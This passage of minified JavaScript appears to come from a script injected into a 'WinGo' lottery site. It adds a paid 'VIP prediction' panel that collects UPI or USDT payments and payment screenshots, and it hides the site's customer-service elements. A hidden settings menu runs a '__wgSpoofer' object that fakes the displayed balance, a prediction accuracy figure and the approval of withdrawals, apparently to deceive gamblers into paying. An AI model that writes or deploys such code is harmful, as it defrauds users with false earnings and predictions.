                X.append("screenshot", U.files[0]);
              fetch("/ar-api/vip-submit", {
                method: "POST",
                body: X,
              })
                .then((i) => i.json())
                .then((i) => {
                  if (i.ok) {
                    let y = [];
                    try {
                      y = JSON.parse(
                        localStorage.getItem("wg_vip_orders") || "[]",
                      );
                    } catch ($) {}
                    (y.unshift({
                      type: this._checkoutType || "upi",
                      utr: w,
                      date: Date.now(),
                      status: "Pending",
                    }),
                      localStorage.setItem("wg_vip_orders", JSON.stringify(y)),
                      (F.textContent = "Submitted ✓"),
                      (F.style.cssText =
                        "background: #10b981; color: #fff; border-color: #10b981;"),
                      setTimeout(() => {
                        ((F.textContent = "Submit Proof"),
                          (F.style.cssText = ""),
                          (F.disabled = !1),
                          this._renderVipHistory(),
                          this._setView("vip-history"));
                      }, 1500));
                  } else
                    (alert(
                      i.error || "Failed to submit proof. Please try again.",
                    ),
                      (F.textContent = "Submit Proof"),
                      (F.disabled = !1));
                })
                .catch((i) => {
                  (console.error(i),
                    alert("Connection error. Please try again."),
                    (F.textContent = "Submit Proof"),
                    (F.disabled = !1));
                });
            }),
          n.querySelector("#btn-vip-copy").addEventListener("click", () => {
            let Z = n.querySelector("#vip-address-val").textContent;
            ((w) => {
              let F = document.createElement("textarea");
              ((F.value = w),
                (F.style.position = "fixed"),
                (F.style.opacity = "0"),
                (F.style.left = "-9999px"),
                n.appendChild(F),
                F.focus(),
                F.select(),
                F.setSelectionRange(0, 99999));
              let X = !1;
              try {
                X = document.execCommand("copy");
              } catch (z) {}
              if ((n.removeChild(F), X)) return Promise.resolve();
              if (navigator.clipboard) return navigator.clipboard.writeText(w);
              return Promise.reject();
            })(Z)
              .then(() => {
                let w = n.querySelector("#btn-vip-copy"),
                  F = w.textContent;
                ((w.textContent = "Copied!"),
                  w.classList.add("copied"),
                  setTimeout(() => {
                    ((w.textContent = F), w.classList.remove("copied"));
                  }, 2000));
              })
              .catch((w) => {
                console.error("Copy failed:", w);
              });
          }),
          n.querySelector("#vip-upi-hint").addEventListener("click", () => {
            rn = (rn + 1) % T.upi.length;
            let Z = T.upi[rn];
            n.querySelector("#vip-address-val").textContent = Z;
            let U = encodeURIComponent(Z),
              w = encodeURIComponent("VIP"),
              F = encodeURIComponent(T.amount),
              X = `upi://pay?pa=${U}&pn=${w}&am=${F}&cu=INR`,
              z = `https://api.qrserver.com/v1/create-qr-code/?size=150x150&data=${encodeURIComponent(X)}`;
            n.querySelector("#vip-qr-img").src = z;
          }),
          n
            .querySelector("#btn-settings-back")
            .addEventListener("click", () => this._setView("menu")),
          n.querySelector("#btn-spoof-reset").addEventListener("click", () => {
            (window.__wgSpoofer.saveSetting("accuracy", 70),
              window.__wgSpoofer.saveSetting("balanceOffset", 5000),
              window.__wgSpoofer.resetBalance(),
              this._syncSettings());
          }));
        let c = [],
          f = n.querySelector(".panel-title img");
        f.style.pointerEvents = "auto";
        let p = () => {
          if (!window.__wgSpoofer || !window.__wgSpoofer.isVip()) return;
          if ((c.push(Date.now()), c.length >= 5)) {
            if (c[c.length - 1] - c[c.length - 5] < 2000)
              ((c.length = 0), this._setView("settings"), this._syncSettings());
            if (c.length > 10) c.splice(0, c.length - 5);
          }
        };
        (f.addEventListener(
          "pointerdown",
          (Z) => {
            (Z.stopImmediatePropagation(), Z.stopPropagation());
          },
          !0,
        ),
          f.addEventListener("pointerup", p, !0),
          f.addEventListener("click", p));
        let v = n.querySelector("#spoof-acc-range"),
          o = n.querySelector("#spoof-acc-num"),
          t = n.querySelector("#spoof-bal");
        (v.addEventListener("input", () => {
          ((o.value = v.value),
            window.__wgSpoofer.saveSetting("accuracy", parseInt(v.value)));
        }),
          o.addEventListener("input", () => {
            ((v.value = o.value),
              window.__wgSpoofer.saveSetting("accuracy", parseInt(o.value)));
          }),
          t.addEventListener("input", () => {
            (window.__wgSpoofer.saveSetting(
              "balanceOffset",
              parseInt(t.value) || 0,
            ),
              window.__wgSpoofer.resetBalance());
          }));
        let l = n.querySelector("#spoof-withdrawals-list");
        if (l)
          l.addEventListener("click", (Z) => {
            let U = Z.target.closest("button[data-id]");
            if (!U) return;
            let w = U.getAttribute("data-id"),
              F = U.classList.contains("btn-approve") ? 1 : 0;
            if (window.__wgSpoofer)
              window.__wgSpoofer.updateWithdrawalStatus(w, F);
            this._renderWithdrawals();
          });
        let q = hn();
        if (q) {
          let Z = n.querySelector("#pro-mode");
          if (Z) Z.textContent = M0(q);
          if (!J0().length) $n();
        }
        let Q = document.createElement("style");
        ((Q.textContent = ".customer,.changlongEnter{display:none!important}"),
          document.head.appendChild(Q),
          N1(n),
          K1(n),
          Fn(n),
          B1(500),
          R1());
        let J = () => {
          let Z = document.querySelector("#app");
          if (!Z) return;
          let U = Z.getBoundingClientRect();
          (this.style.setProperty("--bv-left", U.left + "px"),
            this.style.setProperty("--bv-width", U.width + "px"));
        };
        (J(), new ResizeObserver(J).observe(document.documentElement));
        let O = (Z) => {
          if (typeof Z?.detail?.balance === "number")
            window.__wg_balance = Z.detail.balance;
          if (this._gateView.style.display === "block") this._checkBalance();
        };
        if (
          (window.addEventListener("wg-qualified", O),
          window.addEventListener("wg-balance", O),
          window.addEventListener("wg-open-vip", () => {
            (this._showPanel(),
              this._setView("vip"),
              requestAnimationFrame(() => {
                if ((F0(this, this._panel), parseFloat(this.style.top) < 8))
                  this.style.top = "8px";
              }));
          }),
          Ef)
        ) {
          let Z = document.createElement("span");
          ((Z.className = "card-badge badge-diwali"),
            (Z.textContent =
              Math.floor((1 - T.amount / T.originalAmount) * 100) + "% OFF"),
            n.querySelector(".badge-vip")?.after(Z));
        }
        tc();
      }
      _checkBalance() {
        if (sessionStorage.getItem("wg_qualified")) {
          ((this._body.style.display = "block"),
            (this._gateView.style.display = "none"));
          return;
        }
        let n = window.__wg_balance || 0;
        if (window.__wgSpoofer && window.__wgSpoofer.isVip())
          try {
            let c = JSON.parse(localStorage.getItem("wg_spoof_state"));
            if (c && c.balance !== null) n = c.balance;
          } catch (c) {}
        if (((this._gateBal.textContent = "₹" + Number(n).toFixed(2)), n < 500))
          ((this._body.style.display = "none"),
            (this._gateView.style.display = "block"));
        else
          ((this._body.style.display = "block"),
            (this._gateView.style.display = "none"));
      }
      _showPanel() {
        ((this._mode = "panel"), (this._logo.style.display = "none"));
        let n = this._gateView.style.display === "block";
        if ((this._panel.classList.add("active"), n))
          ((this._body.style.display = "block"),
            (this._gateView.style.display = "none"),
            this._setView("menu"));
        let c = an("panel");
        if (c) kn(this, c);
        else F0(this, this._panel);
      }
      _showLogo() {
        ((this._mode = "logo"),
          this._panel.classList.remove("active"),
          (this._logo.style.display = "block"),
          kn(this, an("logo")));
      }
      _setView(n) {
        this.shadowRoot
          .querySelectorAll(".view")
          .forEach((f) => f.classList.remove("active"));
        let c = this.shadowRoot.querySelector(".view-" + n);
        if (c) c.classList.add("active");
      }
      _startVipCheckout(n) {
        this._checkoutType = n;
        let c = this.shadowRoot,
          f = c.querySelector("#vip-loader");
        ((f.style.display = "flex"),
          setTimeout(() => {
            f.style.display = "none";
            let v =
              "VIP-" +
              Math.floor(Math.random() * 16777215)
                .toString(16)
                .toUpperCase()
                .padStart(6, "0");
            if (((c.querySelector("#vip-order-id").textContent = v), Rn))
              clearInterval(Rn);
            let o = "",
              t = "",
              l = "";
            if (n === "upi") {
              rn = 0;
              let Q = T.upi;
              ((o = Q[0]),
                (t = "₹" + T.amount),
                (c.querySelector("#vip-checkout-title").textContent =
                  "UPI Payment"),
                (c.querySelector("#vip-address-lbl").textContent = "UPI ID"),
                (c.querySelector("#vip-network-lbl").style.display = "none"));
              let J = encodeURIComponent(o),
                O = encodeURIComponent("VIP"),
                Z = encodeURIComponent(T.amount),
                U = `upi://pay?pa=${J}&pn=${O}&am=${Z}&cu=INR`;
              if (
                ((l = `https://api.qrserver.com/v1/create-qr-code/?size=150x150&data=${encodeURIComponent(U)}`),
                Q.length > 1)
              )
                c.querySelector("#vip-upi-hint").style.display = "flex";
              else c.querySelector("#vip-upi-hint").style.display = "none";
            } else
              ((o = T.crypto.trc20),
                (t = `$${T.cryptoAmountUsd.toFixed(2)} USDT`),
                (c.querySelector("#vip-checkout-title").textContent =
                  "Crypto USDT"),
                (c.querySelector("#vip-address-lbl").textContent =
                  "USDT Address"),
                (c.querySelector("#vip-network-lbl").style.display =
                  "inline-block"),
                (c.querySelector("#vip-upi-hint").style.display = "none"),
                (l = `https://api.qrserver.com/v1/create-qr-code/?size=150x150&data=${encodeURIComponent(o)}`));
            ((c.querySelector("#vip-address-val").textContent = o),
              (c.querySelector("#vip-checkout-amount").textContent = t),
              (c.querySelector("#vip-qr-img").src = l));
            let q = () => {
              c.querySelector("#vip-checkout-timer").textContent =
                zc($c()).text;
            };
            (q(), (Rn = setInterval(q, 1000)), this._setView("vip-checkout"));
          }, 2500));
      }
      _renderVipHistory() {
        let c = this.shadowRoot.querySelector("#vip-history-list");
        if (!c) return;
        let f = [];
        try {
          f = JSON.parse(localStorage.getItem("wg_vip_orders") || "[]");
        } catch (p) {}
        if (f.length === 0) {
          c.innerHTML = `
          <div class="vip-history-empty">
            <svg viewBox="0 0 24 24" width="22" height="22" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">
              <circle cx="12" cy="12" r="10" />
              <polyline points="12 6 12 12 16 14" />
            </svg>
            <span class="vip-history-empty-title">No Orders Yet</span>
            <span class="vip-history-empty-sub">Completed payments will appear here</span>
          </div>`;
          return;
        }
        c.innerHTML = f
          .map((p) => {
            let v = new Date(p.date).toLocaleString(),
              o = String(p.type).toLowerCase() === "crypto",
              t = o ? "vip-history-crypto" : "vip-history-upi",
              l = o ? "Crypto" : "UPI",
              q = String(p.status || "Pending"),
              Q =
                q === "Approved"
                  ? "status-approved"
                  : q === "Rejected"
                    ? "status-rejected"
                    : "status-pending",
              J =
                q === "Rejected" && p.remark
                  ? `<div class="vip-history-remark">${p.remark}</div>`
                  : "";
            return `
          <div class="vip-history-row ${t}">
            <div class="vip-history-row-top">
              <span class="vip-history-type">${l}</span>
              <span class="vip-history-status ${Q}">${q}</span>
            </div>
            <span class="vip-history-ref">Ref · ${p.utr}</span>
            <span class="vip-history-date">${v}</span>
            ${J}
          </div>`;
          })
          .join("");
      }
      async _syncVipHistory() {
        let n = [];
        try {
          n = JSON.parse(localStorage.getItem("wg_vip_orders") || "[]");
        } catch (f) {}
        if (!n.length) return;
        let c = n.map((f) => f.utr).filter(Boolean);
        if (!c.length) return;
        try {
          let f = await fetch("/ar-api/vip-sync", {
            method: "POST",
            headers: {
              "content-type": "application/json",
            },
            body: JSON.stringify({
              utrs: c,
            }),
          });
          if (!f.ok) return;
          let p = await f.json();
          if (!p.ok || !p.orders) return;
          let v = !1;
          for (let o of n) {
            let t = p.orders[o.utr];
            if (!t) continue;
            if (o.status !== t.status || (o.remark || "") !== (t.remark || ""))
              ((o.status = t.status), (o.remark = t.remark || ""), (v = !0));
          }
          if (v)
            (localStorage.setItem("wg_vip_orders", JSON.stringify(n)),
              this._renderVipHistory());
        } catch (f) {}
      }
      _syncSettings() {
        if (!window.__wgSpoofer) return;
        let n = window.__wgSpoofer.getSettings(),
          c = this.shadowRoot;
        ((c.querySelector("#spoof-acc-range").value = n.accuracy),
          (c.querySelector("#spoof-acc-num").value = n.accuracy),
          (c.querySelector("#spoof-bal").value = n.balanceOffset),
          this._renderWithdrawals());
      }
      _renderWithdrawals() {
        if (!window.__wgSpoofer) return;
        let n = window.__wgSpoofer.getWithdrawals(),
          c = this.shadowRoot.querySelector("#spoof-withdrawals-list");
        if (!c) return;
        c.innerHTML = "";
        let f = [];
        for (let v in n) f.push(n[v]);
        f.sort((v, o) => o.addTime - v.addTime);
        let p = document.createDocumentFragment();
        (f.forEach((v) => {
          let o = document.createElement("div");
          o.className = "w-item";
          let t = "Processing",
            l = "status-processing";
          if (v.state === 1 || v.state === 2)
            ((t = "Success"), (l = "status-success"));
          else if (v.state === 0 || v.state === 4)
            ((t = "Failed"), (l = "status-failed"));
          ((o.innerHTML = `<div class="w-info"><div class="w-id">${v.withdrawNumber}</div><div class="w-amt">₹${v.amount}</div><div class="w-time">${new Date(v.addTime).toLocaleString()}</div><div class="w-state ${l}">${t}</div></div><div class="w-actions"><button class="btn-approve" data-id="${v.withdrawNumber}">Approve</button><button class="btn-reject" data-id="${v.withdrawNumber}">Reject</button></div>`),
            p.appendChild(o));
        }),
          c.appendChild(p));
      }
    },
  );
function sn() {
  let n =
      location.hash.includes("/saasLottery/WinGo") ||
      location.pathname.startsWith("/WinGo/"),
    c = document.querySelector("prediction-panel");
  if (!c)
    ((c = document.createElement("prediction-panel")),
      document.body.appendChild(c));
  c.dataset.route = n ? "game" : "other";
  let f = document.querySelector(
      ".timer-card.active .card-title, .TimeLeft__C-name",
    ),
    p = String(f?.textContent || "")
      .toLowerCase()
      .replace(/\s+/g, ""),
    v = "";
  if (p.includes("wingo30")) v = "WinGo_30S";
  else if (p.includes("wingo1min") || p.includes("wingo1m")) v = "WinGo_1M";
  else if (p.includes("wingo3min") || p.includes("wingo3m")) v = "WinGo_3M";
  else if (p.includes("wingo5min") || p.includes("wingo5m")) v = "WinGo_5M";
  if (!v) {
    let o = location.hash.match(/gameCode=(WinGo_\w+)/);
    v = o ? o[1] : "";
  }
  if (v && v !== hn()) X0(v);
}
["pushState", "replaceState"].forEach((n) => {
  let c = history[n];
  history[n] = function (...f) {
    (c.apply(this, f), sn());
  };
});
window.addEventListener("hashchange", sn);
setInterval(sn, 500);
setTimeout(sn, 100);
